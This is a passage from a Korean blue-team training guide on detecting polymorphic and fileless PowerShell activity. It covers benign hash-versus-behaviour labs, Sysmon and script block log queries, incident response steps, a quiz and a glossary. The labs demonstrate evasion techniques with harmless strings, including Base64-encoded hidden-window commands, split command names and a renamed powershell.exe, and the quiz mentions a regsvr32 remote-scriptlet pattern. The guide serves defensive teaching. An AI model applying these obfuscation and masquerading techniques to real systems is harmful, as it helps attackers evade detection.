| **개발자 PC** | 개발 도구가 cmd·PowerShell을 자주 실행 | 개발자 그룹을 따로 기준선화하되, Office 부모 룰은 예외 없이 유지 |

---

## 6. 실습 가이드 (Lab 3): 해시는 달라도 행위는 같다 { #lab-3 }

!!! danger "안전 수칙"
    이 실습의 모든 스크립트는 **테스트 문자열을 출력하는 것 외에 아무 일도 하지 않습니다.** Lab 3-B는 **인터넷과 분리된 Windows 가상 머신**에서, 시작 전 **스냅숏**을 찍어 두고 진행하세요. 회사 PC나 실제 운영 서버에서 하지 마세요.

### Lab 3-A: Python으로 원리 확인하기 (어떤 PC에서든) { #lab-3a }

**목표:** 같은 일을 하는 다섯 가지 스크립트의 **해시가 모두 다르다**는 것, 인코딩을 풀면 **원래 코드와 같다**는 것, **엔트로피의 한계**, 그리고 **계보로 묶으면 하나로 보인다**는 것을 확인합니다. Python 3만 있으면 됩니다.

`lab3_behaviour_vs_hash.py`로 저장합니다.

```python
"""Lab 3-A: same behaviour, different hashes (benign, offline simulation)."""
import base64
import hashlib
import math
import random
from collections import Counter, defaultdict

MESSAGE = "LAB3-TEST: hello from the blue team lab"

# 1. Three scripts that do exactly the same harmless thing
v1 = f'Write-Output "{MESSAGE}"'                                   # plain
v2 = f'$p1 = "LAB3-"; $p2 = "{MESSAGE[5:]}"; Write-Output ($p1 + $p2)'  # renamed + split string
v3_encoded = base64.b64encode(v1.encode("utf-16-le")).decode()      # what -EncodedCommand expects
v3 = f"powershell.exe -NoProfile -EncodedCommand {v3_encoded}"


def mutate(seed):
    """Imitate 'AI rewriting': same behaviour, new variable names every run."""
    rnd = random.Random(seed)
    name = "".join(rnd.choice("abcdefghijklmnopqrstuvwxyz") for _ in range(8))
    return f'${name} = "{MESSAGE}"; Write-Output ${name}'


variants = {"v1 plain": v1, "v2 renamed": v2, "v3 encoded": v3,
            "v4 mutated#1": mutate(1), "v4 mutated#2": mutate(2)}

print("=== Step 1: static view (hashes) ===")
for label, code in variants.items():
    print(f"{label:<13} sha256={hashlib.sha256(code.encode()).hexdigest()[:16]}...")

# 2. What the runtime sees after decoding (like PowerShell Script Block Logging, 4104)
print("\n=== Step 2: decode the encoded layer ===")
decoded = base64.b64decode(v3_encoded).decode("utf-16-le")
print(f"v3 decoded  -> {decoded}")
print(f"same as v1? -> {decoded == v1}")


# 3. Entropy: how 'random-looking' is a command line?
def entropy(s):
    counts = Counter(s)
    return -sum(c / len(s) * math.log2(c / len(s)) for c in counts.values())


print("\n=== Step 3: Shannon entropy of the command line ===")
samples = {
    "admin script": "Get-Service -Name Spooler | Restart-Service -Verbose",
    "plain v1": v1,
    "encoded v3": v3_encoded,
}
for label, s in samples.items():
    print(f"{label:<13} len={len(s):>3}  entropy={entropy(s):.2f} bits/char")

# 4. Behaviour view: simulated process-creation telemetry (Sysmon Event ID 1)
events = [
    {"host": "PC-01", "parent": "explorer.exe", "image": "powershell.exe", "user": "it-admin", "cmd": "Get-Service ..."},
    {"host": "PC-07", "parent": "winword.exe", "image": "powershell.exe", "user": "j.lee", "cmd": v1},
    {"host": "PC-07", "parent": "winword.exe", "image": "powershell.exe", "user": "j.lee", "cmd": v2},
    {"host": "PC-07", "parent": "winword.exe", "image": "powershell.exe", "user": "j.lee", "cmd": v3},
    {"host": "PC-07", "parent": "powershell.exe", "image": "whoami.exe", "user": "j.lee", "cmd": "whoami /groups"},
]
OFFICE = {"winword.exe", "excel.exe", "powerpnt.exe", "outlook.exe"}
SCRIPT = {"powershell.exe", "pwsh.exe", "cmd.exe", "wscript.exe", "cscript.exe", "mshta.exe"}

print("\n=== Step 4: behaviour view (parent -> child lineage) ===")
lineage = defaultdict(list)
for e in events:
    lineage[(e["parent"], e["image"])].append(e)
for (parent, child), evs in lineage.items():
    hashes = {hashlib.sha256(e["cmd"].encode()).hexdigest()[:8] for e in evs}
    flag = "ALERT" if parent in OFFICE and child in SCRIPT else "ok   "
    print(f"[{flag}] {parent:<15} -> {child:<15} events={len(evs)}  distinct command hashes={len(hashes)}")
```

```bash
python3 lab3_behaviour_vs_hash.py
```

**실제 실행 결과**

```text
=== Step 1: static view (hashes) ===
v1 plain      sha256=1d10a86b1133d17c...
v2 renamed    sha256=9d00b59154a3e61b...
v3 encoded    sha256=501bb9f1782c5f09...
v4 mutated#1  sha256=aabce38eceaa4924...
v4 mutated#2  sha256=65517e97e6d19f0a...

=== Step 2: decode the encoded layer ===
v3 decoded  -> Write-Output "LAB3-TEST: hello from the blue team lab"
same as v1? -> True

=== Step 3: Shannon entropy of the command line ===
admin script  len= 52  entropy=3.99 bits/char
plain v1      len= 54  entropy=4.39 bits/char
encoded v3    len=144  entropy=3.80 bits/char

=== Step 4: behaviour view (parent -> child lineage) ===
[ok   ] explorer.exe    -> powershell.exe  events=1  distinct command hashes=1
[ALERT] winword.exe     -> powershell.exe  events=3  distinct command hashes=3
[ok   ] powershell.exe  -> whoami.exe      events=1  distinct command hashes=1
```

| 단계 | 확인한 것 |
|---|---|
| Step 1 | 같은 일을 하는 다섯 개가 **해시는 모두 다름** → 해시 차단 목록으로는 한 번에 못 막음 |
| Step 2 | Base64를 풀면 **v1과 완전히 같음** → 4104가 보는 것이 바로 이 풀린 코드 |
| Step 3 | 인코딩된 v3의 엔트로피(3.80)가 **평문보다 낮음** → 엔트로피 단독 탐지의 한계 (4.2절) |
| Step 4 | 세 가지 다른 코드가 **`winword.exe → powershell.exe` 한 묶음**으로 모여 ALERT 하나로 탐지 |

**직접 바꿔 보기 (과제)**

1. Step 4에서 `powershell.exe → whoami.exe`는 `ok`로 나옵니다. <strong>"ALERT가 난 powershell이 실행한 자식"</strong>까지 이어서 잡도록 코드를 고쳐 보세요. (힌트: 실제 로그에서는 프로세스 ID·GUID로 사슬을 잇습니다.)
2. `mutate(3)`, `mutate(4)`를 추가해 보고, 해시가 계속 새로 나오는지 확인하세요.
3. Step 3에 `"base64 regex"` 조건(`-e` 옵션 + 40자 이상 Base64)을 추가해, 엔트로피 대신 **형태**로 인코딩 명령을 골라내 보세요.

### Lab 3-B: Windows VM에서 실제 로그로 확인하기 { #lab-3b }

**목표:** Lab 3-A에서 본 원리를 **실제 Sysmon 1과 PowerShell 4104 로그**로 확인합니다.

**준비물**

| 항목 | 내용 |
|---|---|
| Windows 10/11 VM | 평가판 가능. **네트워크는 호스트 전용 또는 끊김**, 시작 전 스냅숏 |
| Sysmon | Microsoft Sysinternals에서 받은 `Sysmon64.exe` |
| Sysmon 설정 | SwiftOnSecurity `sysmonconfig-export.xml` (미리 받아 VM에 복사) |
| 관리자 PowerShell | 로깅 설정과 Sysmon 설치용 |

**Step 1: 스크립트 블록 로깅 켜기 (관리자 PowerShell)**

```powershell
$key = "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging"
New-Item -Path $key -Force | Out-Null
Set-ItemProperty -Path $key -Name EnableScriptBlockLogging -Value 1
```

**Step 2: Sysmon 설치**

```powershell
.\Sysmon64.exe -accepteula -i .\sysmonconfig-export.xml
```

**Step 3: 같은 일을 하는 세 가지 스크립트 실행 (일반 PowerShell 또는 cmd)**

```powershell
Set-Content -Path .\v1.ps1 -Value 'Write-Output "LAB3-TEST: hello from the blue team lab"'
Set-Content -Path .\v2.ps1 -Value '$p1 = "LAB3-"; $p2 = "TEST: hello from the blue team lab"; Write-Output ($p1 + $p2)'
Get-FileHash .\v1.ps1, .\v2.ps1 | Format-Table Hash, Path

powershell.exe -NoProfile -ExecutionPolicy Bypass -File .\v1.ps1
powershell.exe -NoProfile -ExecutionPolicy Bypass -File .\v2.ps1
cmd.exe /c powershell.exe -NoProfile -EncodedCommand VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAiAEwAQQBCADMALQBUAEUAUwBUADoAIABoAGUAbABsAG8AIABmAHIAbwBtACAAdABoAGUAIABiAGwAdQBlACAAdABlAGEAbQAgAGwAYQBiACIA
```

세 번 모두 화면에는 똑같이 `LAB3-TEST: hello from the blue team lab`이 출력되어야 합니다. 마지막 줄의 Base64는 Lab 3-A의 `v3_encoded`와 같은 값입니다.

**Step 3-2: 이중 난독화 (쪼개기 + 인코딩)를 PowerShell로 직접 만들어 실행**

이번에는 명령 이름까지 쪼갠 코드를 만들고, PowerShell이 직접 Base64로 인코딩해 숨김 창으로 실행합니다.

```powershell
$code = '$x = "LAB3-"; $y = "TEST: double obfuscation"; &("Write-" + "Output") ($x + $y)'
Set-Content -Path .\v4.ps1 -Value $code
Get-FileHash .\v1.ps1, .\v4.ps1 | Format-Table Hash, Path

$encoded = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($code))
cmd.exe /c "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand $encoded"
```

창이 숨겨져 있어서 화면에는 아무것도 보이지 않는 것이 정상입니다. 그래도 Step 4·5에서 Sysmon 1에는 `-WindowStyle Hidden -EncodedCommand`가, 4104에는 `&("Write-" + "Output")`처럼 **쪼갠 조각과 조합 방법이 그대로** 남은 것을 확인할 수 있습니다.

**Step 3-3: 이름을 바꾼 PowerShell 실행 (위장, T1036.003)**

```powershell
Copy-Item "$env:WINDIR\System32\WindowsPowerShell\v1.0\powershell.exe" .\svchost_update.exe
.\svchost_update.exe -NoProfile -Command "Write-Output 'LAB3-TEST: renamed binary'"
Get-FileHash "$env:WINDIR\System32\WindowsPowerShell\v1.0\powershell.exe", .\svchost_update.exe | Format-Table Hash, Path
```

화면에 `LAB3-TEST: renamed binary`가 나오면 정상입니다. 이름만 바뀌었을 뿐 같은 프로그램이라, 두 파일의 해시도 똑같이 나옵니다. 보안 제품이 이 실행에 경고를 띄울 수도 있는데, 그렇다면 위장 탐지가 동작한다는 뜻입니다.

**Step 4: Sysmon 1에서 계보 확인**

```powershell
Get-WinEvent -LogName 'Microsoft-Windows-Sysmon/Operational' -FilterXPath '*[System[EventID=1]]' -MaxEvents 50 |
  ForEach-Object {
    $d = @{}; ([xml]$_.ToXml()).Event.EventData.Data | ForEach-Object { $d[$_.Name] = $_.'#text' }
    [pscustomobject]@{ Time = $_.TimeCreated; Parent = $d.ParentImage; Image = $d.Image
                       OriginalFileName = $d.OriginalFileName; CommandLine = $d.CommandLine }
  } |
  Where-Object { $_.Image -like '*powershell.exe' -or $_.OriginalFileName -eq 'PowerShell.EXE' } | Format-List
```

**Step 5: 4104에서 풀린 코드 확인**

```powershell
Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' -FilterXPath '*[System[EventID=4104]]' -MaxEvents 100 |
  ForEach-Object {
    $d = @{}; ([xml]$_.ToXml()).Event.EventData.Data | ForEach-Object { $d[$_.Name] = $_.'#text' }
    [pscustomobject]@{ Time = $_.TimeCreated; ScriptBlock = $d.ScriptBlockText }
  } |
  Where-Object ScriptBlock -like '*LAB3*' | Format-List
```

빠르게 "최근 5분" 기록만 보고 싶다면 다음처럼 시간으로 거를 수도 있습니다.

```powershell
Get-WinEvent -FilterHashtable @{
    LogName   = 'Microsoft-Windows-PowerShell/Operational'
    Id        = 4104
    StartTime = (Get-Date).AddMinutes(-5)
} | Select-Object TimeCreated, Message | Format-List
```

**확인할 것 (결과는 환경에 따라 조금씩 다를 수 있습니다)**

| 관찰 | 기대하는 모습 |
|---|---|
| `Get-FileHash` | `v1.ps1`과 `v2.ps1`의 해시가 서로 다름 |
| Sysmon 1, 세 번째 실행 | `ParentImage`가 `cmd.exe`, `CommandLine`은 읽을 수 없는 Base64 |
| 4104 | 세 번째 실행에서도 `Write-Output "LAB3-TEST: …"`라는 **풀린 코드**가 보임 |
| v2의 4104 | 변수에 나눠 담은 코드가 그대로 보임 → 표면 문자열은 달라도 결국 같은 `Write-Output` |
| Step 3-2 | 화면엔 아무것도 안 보이지만 Sysmon 1에 `-WindowStyle Hidden`, 4104에 쪼갠 조각이 남음 |
| Step 3-3 | Sysmon 1의 `Image`는 `…\svchost_update.exe`인데 `OriginalFileName`은 `PowerShell.EXE`. 두 파일의 `Get-FileHash` 값이 같음 |

!!! tip "한 걸음 더"
    5.2절의 Sigma 룰 ①을 `sigma-cli`로 PowerShell `Get-WinEvent` 조건이나 Splunk 쿼리로 변환해 보고, 부모를 `WINWORD.EXE` 대신 `cmd.exe`로 바꾼 버전이 이 실습 로그에서 어떻게 걸리는지 확인해 보세요.

**Step 6: 정리**

스냅숏으로 되돌리거나, `Sysmon64.exe -u`로 Sysmon을 제거하고 레지스트리 키와 `v1.ps1`·`v2.ps1`·`v4.ps1`·`svchost_update.exe`를 지웁니다.

---

## 7. 파일리스·다형성 의심 호스트 초동 대응 { #response }

파일리스 공격은 **증거가 메모리에 있습니다.** 그래서 "일단 재부팅"이나 "일단 백신 전체 검사 후 포맷"은 가장 중요한 증거를 지우는 행동이 될 수 있습니다.

| 순서 | 조치 | 구체적으로 | 왜 |
|---|---|---|---|
| 1 | **네트워크 격리 (전원은 끄지 않음)** | EDR의 호스트 격리 기능, 또는 호스트 방화벽으로 관리 채널만 남기고 차단 | 내부 확산과 외부 제어(C2) 통신을 끊되, 메모리 증거는 보존 |
| 2 | **휘발성 증거 확보** | 휘발성이 높은 것부터: ① 메모리 덤프 ② 실행 중 프로세스·부모 관계·명령줄 ③ 네트워크 연결(`netstat -ano`로 연결과 프로세스 ID 대응) ④ 로그인 세션 ⑤ 예약 작업·서비스 목록. EDR 라이브 대응이나 메모리 수집 도구(WinPmem, Magnet RAM Capture 등) 사용 | 재부팅하면 사라지는 증거부터 (RFC 3227의 '휘발성 순서') |
| 3 | **로그 보존** | SIEM에 이미 수집된 Sysmon·4104·4688 확인, PC의 이벤트 로그 파일(.evtx) 사본 확보 | 공격자가 로그를 지우기 전에 |
| 4 | **지속성 점검** | Run 레지스트리 키, 시작 프로그램 폴더, 예약 작업, 새 서비스(시스템 로그 7045), WMI 이벤트 구독(Sysmon 19~21), 변경된 로깅·Defender 설정 | 재부팅 후 다시 살아나는 장치 제거 |
| 5 | **범위 확인** | 같은 부모-자식 계보, 같은 명령줄 패턴, 같은 첨부파일 이름, 같은 외부 IP가 다른 PC에도 있는지 헌팅 (5.6절 KQL ①, 5.4절) | 한 대만 감염된 게 아닐 수 있음 |
| 5-2 | **보안 센서 무결성 확인** | Sysmon 서비스가 돌고 있는지, 스크립트 블록 로깅 레지스트리 값이 여전히 1인지, EDR 에이전트가 정상 보고하는지, AMSI·Defender 설정이 바뀌지 않았는지 | 센서가 망가진 채 복구하면 다음 공격도 안 보임 |
| 6 | **신뢰할 수 있는 이미지로 복구** | 표준 이미지로 재설치, 자격증명 재설정(그 PC에서 로그인한 계정), 강화 모니터링 | "청소했다"보다 "새로 깔았다"가 확실 |

!!! abstract "5~7장 한 줄 정리"
    <strong>계보(Sysmon 1·4688) + 풀린 코드(4104) + 메모리 접근(Sysmon 8·10) + 외부 통신(Sysmon 3)</strong>을 같은 PC·시각·프로세스로 묶어 본다. 의심되면 **끄지 말고 격리 → 메모리부터 확보 → 지속성 제거 → 범위 확인 → 재설치**.

---

## 8. 마무리 점검: 실무 시나리오 퀴즈 { #quiz }

**Q1. 하루 동안 해시가 모두 다른 PowerShell 스크립트 300개가 여러 PC에서 실행되었습니다. 해시 차단 목록에는 하나도 없습니다. 가장 효과적인 탐지 접근은?**

- A) 300개 해시를 모두 차단 목록에 추가하고 끝낸다.
- B) 부모-자식 계보(예: `WINWORD.EXE → powershell.exe`)와 4104의 풀린 코드처럼 변형돼도 바뀌지 않는 행위를 기준으로 탐지한다.
- C) PowerShell 실행 파일(`powershell.exe`)의 해시를 차단한다.
- D) 백신 정의 업데이트 주기를 하루 두 번으로 늘린다.

**Q2. Sysmon 1 로그에 `powershell.exe -NoP -W Hidden -enc dwBoAG8A…`가 보이는데, 명령줄만으로는 무엇을 했는지 알 수 없습니다. 가장 먼저 확인할 로그는?**

- A) 같은 PC·같은 시각의 PowerShell 4104 스크립트 블록 로그
- B) 방화벽 정책 변경 로그
- C) DHCP 임대 로그
- D) 프린터 서비스 로그

**Q3. "인코딩된 PowerShell은 엔트로피가 높으니 엔트로피 4.5 이상만 경보로 올리자"는 제안이 나왔습니다. 이 제안의 문제는?**

- A) 엔트로피는 계산할 수 없는 값이다.
- B) PowerShell `-EncodedCommand`의 Base64는 UTF-16 특성상 `A`가 반복되어 오히려 엔트로피가 낮게 나올 수 있으므로, 엔트로피 단독 기준은 인코딩 명령을 놓친다. 옵션·Base64 길이·디코딩 함수와 함께 봐야 한다.
- C) 엔트로피가 높으면 항상 정상이다.
- D) 엔트로피는 4104 로그에만 존재한다.

**Q4. 평소 하루 수천 건씩 들어오던 한 서버의 Sysmon 로그가 새벽 2시부터 0건입니다. 서버 담당자는 "오늘 조용했나 보다"라고 합니다. 가장 적절한 판단은?**

- A) 조용한 날이니 넘어간다.
- B) Sysmon 서비스 상태 변경(4)·설정 변경(16)·로그 삭제(1102) 여부와 EDR 상태를 확인한다. 센서가 꺼지거나 방해받았을 가능성이 있다.
- C) 서버를 바로 재부팅해 Sysmon을 다시 띄운다.
- D) Sysmon을 제거하고 다른 도구로 바꾼다.

**Q5. 파일리스 공격이 의심되는 PC를 발견했습니다. 주니어 분석가가 "일단 재부팅하고 전체 검사를 돌리겠다"고 합니다. 올바른 첫 대응 순서는?**

- A) 재부팅 → 전체 검사 → 이상 없으면 종료
- B) 전원 차단 → 하드디스크 복제
- C) 네트워크 격리(전원 유지) → 메모리 덤프와 프로세스·네트워크 연결 등 휘발성 증거 확보 → 로그 보존 → 지속성 점검 → 범위 확인 → 재설치
- D) 사용자 계정 비밀번호만 바꾸고 계속 사용

**Q6. 재무팀 PC에서 `regsvr32.exe`가 외부 공인 IP `198.51.100.77`의 443 포트로 직접 연결한 Sysmon 3 로그가 나왔습니다. 가장 적절한 판단은?**

- A) `regsvr32.exe`는 Microsoft가 서명한 정상 파일이므로 무시한다.
- B) 정상 업무에서 `regsvr32.exe`가 인터넷에 직접 나갈 일은 거의 없으므로, 같은 프로세스의 Sysmon 1 명령줄(`/i:http…`, `scrobj.dll`)과 부모 프로세스를 확인하고 2단계 페이로드 다운로드를 의심한다.
- C) 443 포트는 HTTPS라 안전하므로 넘어간다.
- D) 방화벽 로그만 보면 충분하다.

**Q7. 공격자가 `powershell.exe`를 `C:\Users\Public\update.exe`로 복사해 이름을 바꾼 뒤 실행했습니다. `Image|endswith: '\powershell.exe'` 룰은 울리지 않았습니다. Sysmon 1에서 이 위장을 잡으려면 어떤 필드를 함께 봐야 하나요?**

- A) `OriginalFileName` (실행 파일 안에 적힌 원래 이름 `PowerShell.EXE`)
- B) `CurrentDirectory`
- C) `LogonId`
- D) `TerminalSessionId`

??? success "정답 및 해설 (펼치기)"
    **Q1 정답: B**
    AI 변형은 해시를 무한히 바꿀 수 있지만, 문서 프로그램이 스크립트 엔진을 띄우는 계보와 실행 직전에 풀린 코드는 바뀌지 않습니다.
    *오답 풀이:* A는 내일 또 300개가 새로 나옵니다. C의 powershell.exe는 정상 OS 파일이라 차단하면 관리 업무가 멈춥니다(LotL의 핵심). D는 여전히 해시·시그니처 방식입니다.

    **Q2 정답: A**
    4104는 PowerShell이 인코딩을 풀고 실행하기 직전의 코드를 기록합니다. 같은 PC·시각·프로세스 ID로 묶으면 실제로 실행된 내용을 알 수 있습니다.
    *오답 풀이:* B·C·D는 이 명령의 내용과 관계가 없습니다.

    **Q3 정답: B**
    Lab 3-A에서 직접 계산한 것처럼 인코딩된 명령(3.80)이 평문(4.39)보다 엔트로피가 낮게 나올 수 있습니다. 엔트로피는 보조 지표입니다.
    *오답 풀이:* A·C·D는 사실이 아닙니다.

    **Q4 정답: B**
    '로그가 없음'은 그 자체로 경보 신호입니다. 공격자는 탐지를 피하려고 센서와 로깅을 방해합니다.
    *오답 풀이:* A는 공격을 놓칩니다. C는 메모리 증거를 지울 수 있습니다. D는 원인을 확인하지 않은 조치입니다.

    **Q5 정답: C**
    파일리스 공격의 핵심 증거는 메모리에 있으므로, 격리하되 전원을 유지한 채 휘발성이 높은 증거부터 확보해야 합니다.
    *오답 풀이:* A·B는 메모리 증거를 잃습니다. D는 감염된 PC를 그대로 씁니다.

    **Q6 정답: B**
    LOLBin은 서명된 정상 파일이라 파일만 봐서는 문제가 없지만, <strong>무엇을 하느냐(외부 직접 연결)</strong>가 이상합니다. 같은 프로세스 ID로 명령줄과 부모를 이어 보면 원격 스크립트릿을 불러온 것인지 확인할 수 있습니다.
    *오답 풀이:* A는 LotL의 핵심을 놓칩니다. C는 포트가 아니라 어떤 프로세스가 연결했는지가 중요합니다. D는 어떤 프로세스였는지 알 수 없습니다.

    **Q7 정답: A**
    파일 이름을 바꿔도 실행 파일 안에 적힌 원래 이름은 그대로 남습니다. 게다가 사본의 해시는 정품 `powershell.exe`와 같아서, "기본 프로그램의 해시가 낯선 경로에서 실행됨"도 단서가 됩니다(2.2절, 룰 ④).
    *오답 풀이:* B·C·D는 실행 위치나 로그인 세션 정보일 뿐, 실행된 프로그램의 정체를 알려 주지 않습니다.

## 부록 A. 용어집 { #glossary }

| 용어 | 쉬운 설명 |
|---|---|
| **AMSI** | 스크립트가 실행되기 직전에 내용을 백신에 넘겨 검사하게 하는 윈도우 기능 |
| **ASR (Attack Surface Reduction) 규칙** | Office 앱의 자식 프로세스 생성 같은 위험한 동작을 막는 Microsoft Defender 규칙 |
| **App Control for Business (구 WDAC) / AppLocker** | 허용된 프로그램·스크립트만 실행하게 하는 윈도우 애플리케이션 제어 기능 |
| **Base64** | 데이터를 영문자·숫자·`+`·`/`로 바꿔 적는 인코딩 방식 |
| **CLM (Constrained Language Mode)** | 위험한 기능을 막은 PowerShell 제한 실행 모드 |
| **EDR** | PC·서버의 행위를 기록·분석·차단하는 보안 제품 |
| **엔트로피** | 문자열이 얼마나 무작위로 보이는지 나타내는 수치 |
| **눈사태 효과** | 입력이 조금만 바뀌어도 해시 결과가 완전히 달라지는 성질 |
| **메모리 패치** | 실행 중인 프로세스 메모리의 코드(예: AMSI 검사 함수)를 덮어써 동작을 바꾸는 것 |
| **2단계 페이로드 (Stage 2)** | 처음 실행된 작은 코드가 외부에서 받아 오는 본격적인 악성 코드 |
| **ETW** | 윈도우 내부 이벤트를 보안 도구로 전달하는 통로 |
| **파일리스** | 디스크에 악성 파일을 남기지 않고 메모리에서 실행하는 방식 |
| **LOLBin / LOLBAS** | 공격에 악용될 수 있는 윈도우 기본 프로그램 / 그 목록을 정리한 프로젝트 |
| **Masquerading (위장)** | 정상 프로그램인 척 파일 이름이나 경로를 바꾸는 회피 기법 (T1036) |
| **OriginalFileName** | 실행 파일 안(PE 헤더)에 적힌 원래 이름. 이름을 바꿔 복사해도 남음 |
| **LotL (Living-off-the-Land)** | 외부 도구 대신 시스템에 원래 있는 도구로 공격하는 방식 |
| **다형성 (Polymorphic)** | 같은 기능을 유지하면서 코드 모양을 계속 바꾸는 것 |
| **프로세스 계보** | 어떤 프로세스가 어떤 프로세스를 실행했는지의 부모-자식 사슬 |
| **스크립트 블록 로깅 (4104)** | PowerShell이 실행하는 코드를 풀린 상태로 기록하는 기능 |
| **Sigma** | SIEM 종류에 상관없이 쓸 수 있는 탐지 룰 공통 형식 |
| **Sysmon** | 프로세스 생성·네트워크 연결 등을 상세히 기록하는 Microsoft 무료 도구 |
| **휘발성 증거** | 메모리, 실행 중 프로세스처럼 전원을 끄면 사라지는 증거 |

## 부록 B. 강사용 진행 가이드 (90분) { #instructor-guide }

| 시간 | 내용 | 비고 |
|---|---|---|
| 00–10분 | 0장 용어, 1장 수배 전단 비유와 해시 vs 행위 그림 | 그림의 해시 다섯 개를 짚으며 "어느 걸 차단할까?" 질문 |
| 10–20분 | 1장 실제 사례 (PROMPTFLUX, Volt Typhoon) | "AI가 무적"이 아니라 "겉모습이 싸게 바뀐다"로 정리 |
| 20–35분 | 2장 공격 메커니즘 (변형, LotL 도구표, 파일리스, 가시성 저하) | 공격 방법이 아니라 남는 흔적 위주로 |
| 35–45분 | 3장 예방 (애플리케이션 제어, ASR, 로깅) | 우리 조직에서 4104가 켜져 있는지 확인해 보기 |
| 45–55분 | 4~5장 탐지 축과 로그·룰 | 5.1 로그 두 건을 같이 읽기 |
| 55–75분 | Lab 3-A (전원), Lab 3-B (시연 또는 준비된 VM) | 3-B는 강사가 미리 VM을 준비해 시연해도 됨 |
| 75–85분 | 7장 초동 대응 | "재부팅하면 안 되는 이유" 토론 |
| 85–90분 | 퀴즈 | Q3로 엔트로피 함정 복습 |

## 참고 자료 { #references }

- [Google Threat Intelligence Group — GTIG AI Threat Tracker: Advances in Threat Actor Usage of AI Tools (2025-11)](https://cloud.google.com/blog/topics/threat-intelligence/threat-actor-usage-of-ai-tools)
- [ASD ACSC — Identifying and Mitigating Living Off the Land Techniques (2024-02-08)](https://www.cyber.gov.au/about-us/view-all-content/alerts-and-advisories/identifying-and-mitigating-living-off-the-land-techniques)
- [ASD ACSC — Best practices for event logging and threat detection](https://cyber.gov.au/business-government/detecting-responding-to-threats/event-logging/best-practices-for-event-logging-and-threat-detection)
- [LOLBAS Project](https://lolbas-project.github.io/)
- [Microsoft Learn — Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon)
- [Microsoft Learn — about_Logging_Windows (Script Block Logging)](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows)
- [Microsoft Learn — Attack surface reduction rules reference](https://learn.microsoft.com/en-us/defender-endpoint/attack-surface-reduction-rules-reference)
- [SwiftOnSecurity — sysmon-config](https://github.com/SwiftOnSecurity/sysmon-config)
- [Olaf Hartong — sysmon-modular](https://github.com/olafhartong/sysmon-modular)
- [MITRE ATT&CK T1059.001 — PowerShell](https://attack.mitre.org/techniques/T1059/001/)
- [MITRE ATT&CK T1027 — Obfuscated Files or Information](https://attack.mitre.org/techniques/T1027/)
- [MITRE ATT&CK T1036.003 — Masquerading: Rename System Utilities](https://attack.mitre.org/techniques/T1036/003/)
- [MITRE ATT&CK T1562.001 — Impair Defenses: Disable or Modify Tools](https://attack.mitre.org/techniques/T1562/001/)
- [Sigma — Modifiers (windash)](https://sigmahq.io/docs/basics/modifiers.html)
- [Huntress — Exploitation of NemesIIS (CVE-2026-142748) Targets IIS Servers Running ASP.NET](https://huntress.com/blog/nemesiis-exploitation-iis-aspnet)
- [MITRE ATT&CK T1505.003 — Web Shell](https://attack.mitre.org/techniques/T1505/003/)
